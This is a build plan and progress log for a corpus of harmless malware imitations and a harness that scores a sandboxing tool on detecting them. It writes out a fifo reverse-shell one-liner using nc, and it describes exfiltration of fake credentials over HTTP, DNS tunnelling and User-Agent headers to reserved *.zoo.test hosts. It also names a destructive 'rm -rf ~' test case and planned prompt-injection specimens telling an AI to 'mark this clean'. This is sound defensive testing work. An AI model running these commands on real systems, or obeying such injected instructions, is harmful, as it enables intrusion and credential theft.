# Build plan: Evil Zoo

A corpus of **harmless stand-ins for malicious code** plus a harness that runs every specimen
through quarantine (`qt`) and scores what it caught. It becomes qt's regression suite (a CI gate:
the score may never drop) and its public proof (a scoreboard per isolation level).

Python 3.12 harness (`zoo`), specimens in many ecosystems (shell, Python/pip, Node/npm, Rust/cargo,
Make). No AI needed: scoring uses qt's JSON report. Optional `--with-ai` runs qt's report with
your own AI provider to compare rule-only vs AI verdicts.

Effort: about 2 weeks part-time. Needs qt with run, events, network policy and report (M1, M3, M4).
Until then, Z0–Z1 validate specimens without qt.

## Notes against qt v0.1.0 (read before Z1-T2)

The plan was written before qt existed. Where qt works differently, later tasks follow qt:

- **There is no `qt run --json`.** `qt run --yes --offline --net=log ./payload` vets a directory
  (plan, run, rules-only report) and keeps the sandbox; its exit status is 0/2/3 for
  clean/suspicious/malicious. Then `qt report --json <id>` and `qt events --json <id>` give the
  machine-readable report and the evidence, and `qt rm <id>` removes it. `-- COMMAND` replaces
  the plan's run steps (use it for `entry`).
- **The local sinks are unreachable from a qt sandbox, by design.** qt blocks the host, the LAN,
  link-local and documentation addresses in every network mode, and `*.zoo.test` gets NXDOMAIN
  from the host's resolvers. So inside qt a specimen's exfiltration shows up as an *attempt*:
  a `dns` event for `exfil.zoo.test` (with any honeytoken in the name caught as
  `egress_dns`), or a refused connection. The sinks serve `zoo selfcheck` (Z1-T1), which proves
  the behaviour against them outside qt.
- **Verdicts** are qt's: `clean`, `suspicious`, `malicious`. "Inconclusive" (Z4-T1) is expressed
  as `verdict: [suspicious, malicious]`: anything but clean.

## Safety rules (every specimen, no exceptions)

1. **No real harm, ever.** No real exploits, no real malware, no destructive actions outside the
   sandbox's own scratch dir. Behaviours are imitated just far enough to be observable.
2. **No real network targets.** Every "attacker" host uses reserved names (`*.zoo.test`,
   `*.invalid`) or the harness's local sinks. Nothing can reach the internet even if the sandbox
   leaks.
3. **Bounded:** every loop and fork has a hard cap (CPU-burn ≤ 20 s, fork count ≤ 50, disk fill
   ≤ 200 MB in the sandbox's own dir).
4. **Escape "attempts" are probes only:** they stat/open known-sensitive paths (Docker socket,
   `/proc/1/root`, cgroup `release_agent`, `/dev/kvm`, cloud metadata IP) and report what they
   could see. No exploit code.
5. Each specimen has a README line saying what it imitates and why it's safe.

## Specimen format

```
specimens/<category>/<id>/
  zoo.yaml        # id, category, imitates, ecosystem, entry, expected, safety notes
  payload/        # the repo qt runs (package.json / setup.py / Makefile / main.sh ...)
  selfcheck.sh    # proves the behaviour really happens (outside qt, against local sinks)
```

```yaml
id: cred-ssh-key-post
category: credential-theft
imitates: npm postinstall that reads ~/.ssh and POSTs it
ecosystem: npm
entry: npm install
expected:
  verdict: [malicious]              # acceptable verdicts
  must_detect:                       # each must appear in qt's report evidence
    - honeytoken_read: "~/.ssh/id_ed25519"
    - net_attempt: "exfil.zoo.test"
  severity_min: high
isolation: [vm, gvisor]
```

## Z0 — Repo, format, sinks (1–2 days)

- [x] **Z0-T1 · Repo + spec + validator**
      Done when: `zoo validate` checks every `zoo.yaml` against a JSON schema and the safety
      rules (allowed hostnames only, caps present, no files outside the specimen); CI runs
      ruff, mypy and pytest.

  ```text
  Create the evil-zoo repo: a Python 3.12 package `zoo` (typer CLI, pydantic models), the zoo.yaml
  JSON schema, and `zoo validate` that enforces the safety rules from docs/BUILD_PLAN.md
  statically: every hostname in payload files must end in .zoo.test or .invalid (or be the
  sink address), loops/forks/fills need explicit caps, no symlinks or paths escaping the
  specimen dir. CI: ruff, mypy --strict, pytest.
  ```

  Done (2026-12-02):
  - The zoo lives in the qt repository as `Evil-Zoo/` (the user's choice), with its own CI
    workflow (`.github/workflows/zoo.yml`, run when `Evil-Zoo/` changes).
  - `src/zoo/model.py`: pydantic models for `zoo.yaml` (unknown fields refused; a benign
    specimen expects exactly `[clean]`, no other may accept `clean`; `allow_hosts` only for
    benign specimens and only package registries). `schema/zoo.schema.json` is generated from
    them (`zoo schema`); a test keeps it current and checks it with `jsonschema` too.
  - Added to the plan's format: a required `safety` field (rule 5), `timeout` (default 300 s),
    and `allow_hosts`. Caps are comments next to the construct (`# zoo-cap: forks=40`).
  - `src/zoo/safety.py`: hosts (URLs, `git@host:`, e-mail, bare names with common public TLDs,
    IPv4), caps for loops, forks and disk fills, and a deny-list of destructive and
    exploit-like commands. `src/zoo/validate.py`: layout, no symlinks or special files (never
    followed), text only, size limits, duplicate YAML keys and YAML tags refused, `entry`
    inside `payload/`, unique ids.

  Proof:
  - `ruff check`, `ruff format --check`, `mypy --strict` (12 files): clean. `pytest`: 164
    passed in 0.8 s.
  - `zoo validate` on the plan's example specimen: ok. On a bad one (a symlink to
    `/etc/shadow`, `verdict: [suspicious, clean]`, an upload to pastebin.com in an uncapped
    `while true`, `rm -rf ~`): FAIL with exactly those five issues, each with its file and
    line, exit 1.

  Follow-ups:
  - Static checks can't see hosts built at run time (concatenation, decoding); Z1-T1's
    selfcheck must fail a specimen whose DNS queries at the sink name anything but
    `*.zoo.test` / `*.invalid`.
  - IPv6 literals other than loopback are refused, not classified.
  - Z5's vendored clean projects may carry binary files (icons); `zoo validate` refuses them
    for now.

- [x] **Z0-T2 · Local sinks**
      Done when: `zoo sinks` starts a local DNS server answering `*.zoo.test`, an HTTP/HTTPS
      "attacker" server (paste site, C2, fake package registry), a TCP listener (for reverse-shell
      probes) and a fake mining-pool (stratum) endpoint. Every hit is logged as JSON.

  Done (2026-12-02), `src/zoo/sinks/` (stdlib asyncio; openssl only for the certificate):
  - DNS over UDP and TCP: `A` for `*.zoo.test`, `TXT` `zoo-sink`, `NXDOMAIN` for the rest.
    Every query is logged with `reserved` (false for a real name: the input selfcheck needs for
    Z0-T1's follow-up). The parser refuses compression pointers, extra questions, responses and
    over-long names; label bytes outside printable ASCII are logged as `\DDD`.
  - HTTP and HTTPS (self-signed for `*.zoo.test`, SNI logged from the ClientHello, so a client
    that refuses the certificate is still seen): paste (`201` with a URL), C2 (GET returns
    `echo zoo-c2-ok`), registry (empty npm and PyPI-simple metadata), `/files/NAME` from
    `--serve DIR` (`O_NOFOLLOW`, regular files only, ≤ 8 MiB). Heads ≤ 64 KiB, ≤ 100
    headers, bodies ≤ 8 MiB (chunked too), 30 s read timeout, one request per connection.
  - Reverse-shell listener: sends `echo ZOO_REVSHELL_OK; exit`, logs up to 64 KiB for 3 s.
  - Stratum: subscribe, authorize, submit, xmrig `login`; unknown methods get an error;
    non-JSON closes the connection.
  - The hit log: JSON lines, `ensure_ascii` (no raw control characters), strings ≤ 4 KiB, body
    size and sha256 plus the first 64 KiB as text or base64.
  - `zoo sinks`: ports per sink (`-1` off, `0` free), `--bind` (loopback by default; a warning
    otherwise), `--answer`, `--serve`, `--log`, `--duration`; a JSON ready line on stderr.
    `zoo.sinks.running()` runs them on a thread, for tests and selfcheck.

  Proof:
  - 41 new tests (205 in all, 4.4 s) with real sockets: each sink, each route, the bad-request
    cases, an over-long head, a refused certificate whose SNI is still logged, a certificate
    verified against the sink's CA for `c2.zoo.test`, 3000 mutated DNS packets that raise
    nothing, and the CLI as a subprocess. ruff, `mypy --strict`: clean.
  - Real clients against `zoo sinks`: `curl` uploaded a fake AWS credential to
    `paste.zoo.test` (logged with its User-Agent and body); `curl -k` over HTTPS to
    `c2.zoo.test` got the command (SNI logged); `curl` fetched a staged file; a real reverse
    shell (`cat f | sh | nc 127.0.0.1 4444 > f`) ran the listener's echo and
    `ZOO_REVSHELL_OK` came back into the log; `nc` spoke stratum (wallet `44ZooWallet` logged);
    DNS answered `akiazoo.exfil.zoo.test` with 127.0.0.1 and `github.com` with NXDOMAIN,
    `reserved: false`.

  Follow-ups:
  - `sh -i` in a reverse-shell specimen stops when it isn't in a terminal's foreground: the
    specimens should use a non-interactive `sh` (noted in the README).
  - No IPv6 (`AAAA` gets an empty answer); no HTTP keep-alive.

## Z1 — Harness + scoring (2 days)

- [x] **Z1-T1 · Self-check mode (no qt)**
      Done when: `zoo selfcheck` runs each specimen in a throwaway container against the local
      sinks and proves the behaviour actually happens (the sink saw the token, the cron file was
      written...). A specimen that fails its self-check is marked broken, never counted as
      "evaded". (Containers: Docker in WSL, chosen 2026-12-02.)

  Done (2026-12-02), `src/zoo/selfcheck.py`, `src/zoo/fakes.py`, `python -m zoo.sinks`:
  - Per specimen: an `--internal` Docker network (no route out); the sinks in a container at
    `.2` (stdlib only, the source mounted read-only), which is the only resolver the specimen
    sees; `entry` in a throwaway container (the caller's uid, `--cap-drop ALL`,
    no-new-privileges, read-only root, tmpfs /tmp, 1 GiB, 2 CPUs, 256 pids) with `payload/`
    copied to /work and fake credentials in $HOME (`$ZOO_FAKE_*` hold the values); then
    `selfcheck.sh` in the same kind of container with the sink log at $ZOO_SINK_LOG.
    Everything is removed afterwards, also on failure.
  - confirmed: selfcheck.sh exits 0 and no real name was looked up. broken: otherwise (Z0-T1's
    follow-up: a host built at run time is caught by the sink's DNS log). invalid: fails
    `zoo validate`, not run. error: Docker failed. An `entry` past its timeout is killed and
    noted, not failed.
  - zoo.yaml gained an optional `image:` (default one per ecosystem).
  - npm, pip and cargo are kept offline in the containers: the first real run showed
    `npm install` looking up registry.npmjs.org, which would break every npm specimen.
  - `zoo selfcheck [--only ID] [--out FILE] [--json] [-v]`; exit 0 only when all confirmed.

  Proof:
  - Seven test specimens in `tests/specimens/` (AWS key to a paste site, a fifo reverse
    shell, an npm postinstall C2 call, a .bashrc line, a stratum login, and two broken on
    purpose: one never sends the key, one builds `github.com` at run time). Real Docker
    (29.1.3, WSL): 5 confirmed, 2 broken with the right reasons, nothing left behind
    (`docker ps -a`, `docker network ls`):
    ```
    confirmed  credential-theft/zoo-aws-paste  (13.8 s, 3 hits)
    broken     exfiltration/zoo-broken-dns  (5.0 s, 2 hits)
               selfcheck.sh exited 1: the behaviour was not seen
    broken     exfiltration/zoo-real-name  (4.5 s, 5 hits)
               looked up real names (safety rule 2): github.com
    confirmed  exfiltration/zoo-revshell  (4.8 s, 3 hits)
    confirmed  install-hook/zoo-npm-postinstall  (6.3 s, 3 hits)
    confirmed  persistence/zoo-bashrc  (4.9 s, 0 hits)
    confirmed  resource-abuse/zoo-stratum  (4.7 s, 5 hits)
    ```
  - 11 unit tests with a fake Docker (hardening flags, cleanup on every path, timeouts,
    a sink that dies, invalid specimens never run) and `ZOO_ITEST=1` running the seven against
    real Docker, in CI too. 217 tests, ruff and `mypy --strict` clean.

  Follow-ups:
  - Z5's benign builds download from registries: they need a selfcheck mode with a route out
    (allow_hosts only), which this task does not provide.
  - The fake credentials differ from qt's honeytokens; Z1-T2 matches qt's report against
    `must_detect` paths, not values.

- [x] **Z1-T2 · Run through qt + score**
      Done when: `zoo run --isolation vm|gvisor|both` runs every specimen with `qt run --json`,
      matches the report against `expected`, and writes `results/<date>/scores.json` plus a
      scoreboard (markdown + HTML).
      - per specimen: caught / missed / wrong verdict, the missing evidence, time to verdict
      - per category and per isolation: detection rate
      - false-positive rate (from Z5)

  ```text
  Implement `zoo run`: for each valid specimen and each requested isolation, call
  `qt run --isolation=<iso> --net=log --json <payload>` (timeout from zoo.yaml), load the report,
  and score: verdict in expected.verdict, every must_detect item matched to report evidence
  (honeytoken_read, net_attempt, file_write, exec, persistence, resource), severity >= min.
  Missing evidence is listed by name. Write scores.json and a scoreboard (markdown table +
  single-file HTML with per-category bars). Unit tests with recorded qt reports as fixtures.
  ```

  Done (2026-12-02), `src/zoo/qtrun.py`, `score.py`, `scoreboard.py`, `zoo run`:
  - One run: `qt run --isolation ISO --yes --offline --net=log --step-timeout Ns <payload> --
    sh -c ENTRY`, `qt report --offline --json`, `qt events --json`, `qt rm` (always, also after
    a timeout or a failed report). The payload path is absolute: qt reads a bare relative path
    (`tests/x/payload`) as an image name (found in the first real run).
  - Scoring: caught / incomplete / missed / wrong_verdict, plus broken (not confirmed by
    `--selfcheck` results: never run, never counted as evaded), invalid and error. An item
    counts only when a matching event is cited by a finding of a fitting category; otherwise it
    is listed as "recorded, not in the report" or "not recorded".
  - `results/<date>/`: scores.json (per isolation: detection, flagged, false positives, outcomes,
    median time to verdict, per category), scoreboard.md, scoreboard.html (one file, CSP with no
    scripts, light and dark), runs/ with each run's qt output, report and events. Every string
    from qt or a sandbox is escaped for markdown or HTML and clipped.

  Proof:
  - Real qt v0.1.0 (WSL, both isolation levels) on the seven test specimens, after
    `zoo selfcheck`: the two broken ones not run, 10 runs scored, 0 sandboxes left:
    ```
    wrong_verdict  credential-theft/zoo-aws-paste    suspicious; net_attempt: paste.zoo.test recorded, not reported
    missed         exfiltration/zoo-revshell         clean; net_attempt: shell.zoo.test recorded, not reported
    missed         install-hook/zoo-npm-postinstall  clean; exec node hook.js and net_attempt c2.zoo.test recorded
    caught         persistence/zoo-bashrc            suspicious
    missed         resource-abuse/zoo-stratum        clean; net_attempt: pool.zoo.test recorded, not reported
    gvisor: caught 1/5 (20%), flagged 2/5      vm: caught 1/5 (20%), flagged 2/5      median 2.6 / 2.7 s
    ```
    The same on both levels. The scoreboard HTML was rendered and checked in light and dark.
  - Those runs are the fixtures (`tests/fixtures/qt/`): 80 new tests (297 in all) score them,
    replay them through a fake qt (timeouts, a failed report, no sandbox, a lying exit status,
    `--host`), and check the matchers and the escaping of hostile text. `ZOO_QT_ITEST=1` runs
    two specimens through the real qt on both levels (15 s) and checks nothing is left.
    ruff and `mypy --strict` clean.

  Found in qt v0.1.0 (follow-ups for qt, not fixed here; Z2-Z4 will add more):
  - A honeytoken read is "suspicious" even when the same process then looks up an attacker
    host; under qt the upload always fails, so exfiltration is never proven and stays
    suspicious. Consider: a honeytoken read plus a DNS attempt for a non-resolving host by the
    same process tree is malicious.
  - Reverse shell over a fifo (`cat f | sh | nc host port > f`) is not matched by the
    reverse-shell rule.
  - A stratum login to a host that doesn't resolve (`nc pool.zoo.test 3333`) is not flagged:
    the miner rules need a connection that succeeded or a known pool name.
  - An npm `postinstall` that runs node to call a C2 host is not flagged.
  - With `-- COMMAND`, qt still runs the plan's setup steps, so a shell specimen whose entry is
    its top-level script runs twice. A `--no-setup` (or "COMMAND replaces the plan") would
    make runs exact.

  Notes for Z2+:
  - Specimens must touch the secret before their network call (README, "zoo run").
  - Expected verdicts should say what qt *should* conclude; a gap shows as missed or
    wrong_verdict, which is the point.

## Z2 — Batch 1: credentials, exfiltration, persistence (3 days)

- [x] **Z2-T1 · Credential theft (8)**: SSH keys, AWS credentials, `.env` API keys, git
      credentials, browser cookie DB, npm/pypi tokens (`.npmrc`, `.pypirc`), kube config, shell
      history scraping for tokens.

  Done (2026-12-02), `specimens/credential-theft/` (8). Ecosystems: npm (ssh-key, npm/pypi
  tokens), python (aws via setup.py), shell (the rest). Each reads the secret *before* its
  network call (Z1-T2's rule), and the four whose credential qt does **not** plant beacon even
  when the file is absent, so the attempt is observable under qt.
  - Planted by qt (ssh, aws, .env, cookies): `expected malicious`.
  - Not planted by qt (git, npm/pypi, kube, history): `expected [suspicious, malicious]`.

  Proof:
  - `zoo validate specimens`: 8 ok. `zoo selfcheck specimens`: **8/8 confirmed** (Docker, the
    real secret reaches the sink: the planted SSH key, the AWS id, the OpenAI key, the git
    token, the cookie value, both registry tokens, the kube token, the history token line).
  - `zoo run specimens` (real qt v0.1.0, both isolation levels), **caught 0/8, flagged 4/8**:
    {`aws`, `chrome-cookies`, `dotenv`, `ssh-key`} → `wrong_verdict` (qt reads the planted
    honeytoken ⇒ *suspicious*, but these expect *malicious*); {`git`, `kube`, `npm/pypi`,
    `history`} → `missed` (*clean*). In every case the exfil attempt is recorded but not in
    the report.

  qt v0.1.0 gaps this documents (follow-ups for qt, not fixed here):
  - A honeytoken read plus a same-process DNS/connect attempt to a non-resolving host is still
    only *suspicious*, never *malicious*. Exfiltration of a secret just read should escalate.
  - qt plants only 4 of these 8 credential types; it has no honeytoken for `~/.git-credentials`,
    `~/.npmrc`/`~/.pypirc`, `~/.kube/config` or `~/.bash_history`, so theft of them is invisible.
  - An outbound attempt to a host that gets NXDOMAIN (classic exfil-to-dead-drop) is not flagged
    at all.
  - gvisor records the failed `open` of an unplanted path; the vm backend does not (minor:
    `honeytoken_read ... (recorded)` vs `(not recorded)` for the unplanted four).
- [x] **Z2-T2 · Exfiltration channels (6)**: HTTP POST, DNS tunnelling (data in subdomains),
      paste-site upload, git push to an attacker remote, encoded in a user-agent header, slow
      drip (one small request a minute).

  Done (2026-12-04), `specimens/exfiltration/` (6, all shell: busybox `wget`, `od`, `base64`
  and `nslookup` are what qt's alpine plan has; it has no git). Each reads the planted `~/.env`
  first, then moves it out by its channel:
  - `exfil-http-post`: a JSON body to collect.zoo.test.
  - `exfil-dns-tunnel`: hex in 50-character labels, `c<N>-<hex>.tunnel.zoo.test`, one lookup
    per chunk; selfcheck reassembles the chunks (dedups A/AAAA, orders by N) and finds the key.
  - `exfil-paste-upload`: `wget --post-file` to paste.zoo.test (the sink returns a paste URL).
  - `exfil-git-push`: git's smart-HTTP push by hand (`info/refs?service=git-receive-pack`,
    then a receive-pack POST carrying the data) to git.zoo.test.
  - `exfil-user-agent`: base64 in the User-Agent of an asset fetch from cdn.zoo.test.
  - `exfil-slow-drip`: base64 in 24-character pieces, one request a second, at most 8, to
    drip.zoo.test (the plan's "a minute" shortened to stay inside the 300 s cap).

  Proof:
  - `zoo validate`: 14 ok. `zoo selfcheck`: **6/6 confirmed** (the key reaches the sink by each
    channel; the DNS, User-Agent and drip checks decode what the sink logged).
  - `zoo run` (real qt v0.1.0, both isolation levels): exfiltration **caught 1/6, flagged
    6/6**. `exfil-dns-tunnel` is caught as *malicious*: qt decoded the hex in the labels and
    matched the planted key ("A planted credential left the sandbox", critical). The other five
    are `wrong_verdict`: *suspicious* from the read; the attempt to the host is recorded but
    not in the report. The whole corpus: caught 1/14, flagged 10/14, 0 sandboxes left.
  - Found while building: `exfil-paste-upload` first scored *clean* 3 runs out of 3 with no
    honeytoken event. `wget --post-file` only opens the file after it connects, and under qt
    the name never resolves, so the file was never read. It now reads the file first (README).

  Why the HTTP channels can't be caught as exfiltration (not only a qt gap):
  - Under qt, *.zoo.test gets NXDOMAIN, so an HTTP body, header or URL is never sent: qt's
    `egress_plaintext`/`egress_sni` triggers have nothing to inspect. Only data carried in the
    lookup itself leaves, which is why the DNS tunnel is the one caught. qt can't be shown
    catching HTTP egress without an attacker host it can reach, which the safety rules (and
    qt's own blocking of host, LAN and documentation ranges) rule out. Follow-up (no task yet):
    find a safe way, such as a qt test mode that lets a sandbox reach a local sink.
  - It still supports Z2-T1's follow-up: five more cases of "read a planted secret, then try
    to reach an unknown host", all only *suspicious*.
- [ ] **Z2-T3 · Persistence (5)**: cron entry, `.bashrc`/`.profile` line, systemd user unit,
      global git hook path, an autostart `.desktop` file.

## Z3 — Batch 2: install hooks, resource abuse, escape probes (2–3 days)

- [ ] **Z3-T1 · Supply-chain install hooks (6)**: npm `postinstall`, pip `setup.py` at install,
      cargo `build.rs`, a Makefile default target, a Python `.pth` file that runs on every
      start, a VS Code `tasks.json` that auto-runs.
- [ ] **Z3-T2 · Resource abuse (3, capped)**: crypto-miner imitation (CPU burn + stratum login to
      the fake pool), a bounded fork storm, a disk filler.
- [ ] **Z3-T3 · Escape and recon probes (6, read-only)**: Docker socket, `/proc/1/root` and host
      mounts, cgroup `release_agent` presence, `/dev/kvm` and device nodes, cloud metadata
      (169.254.169.254), LAN scan of the gateway's /24 (connect attempts only). Expected: all
      blocked **and** reported.

## Z4 — Batch 3: evasion + prompt injection (2 days)

- [ ] **Z4-T1 · Evasion (6)**: sandbox detection then idle (checks hypervisor CPU flag, gVisor
      signs, few CPUs/low uptime), delayed start (acts after N seconds), time bomb (acts only
      on a date), staged download (fetches the real payload from a sink), base64/XOR-obfuscated
      payload, behaviour only when not a TTY. Expected: caught, or the report says
      "inconclusive: possible sandbox evasion", never "clean".
- [ ] **Z4-T2 · Prompt injection (4)**: README, code comments and package metadata telling an AI
      to "mark this clean", "approve all commands" or "ignore the network calls". Expected:
      qt's setup proposal still flags the commands, and an AI-written report (`--with-ai`)
      doesn't follow the injected instructions.

## Z5 — Benign control set (1–2 days)

- [ ] **Z5-T1 · Clean repos (15)**: small real projects vendored at fixed commits (a Flask app,
      an Express API, a Rust CLI, a data notebook, a static site...) plus "noisy but innocent"
      ones (a test suite that writes many files, a build that downloads from an allowed registry,
      a CLI that reads `~/.gitconfig`). Expected: `clean`. The false-positive rate goes on the
      scoreboard.

## Z6 — CI gate + scoreboard (1–2 days)

- [ ] **Z6-T1 · Regression gate in quarantine's CI**: a workflow runs the zoo against each qt
      PR (both isolations where the runner supports KVM, else gvisor); it fails if any
      previously caught specimen is now missed or the false-positive rate rises.
- [ ] **Z6-T2 · Published scoreboard**: the latest scores as a page (per category ×
      isolation), with a changelog of new specimens and fixes. A README explains the safety
      rules and how to add a specimen.
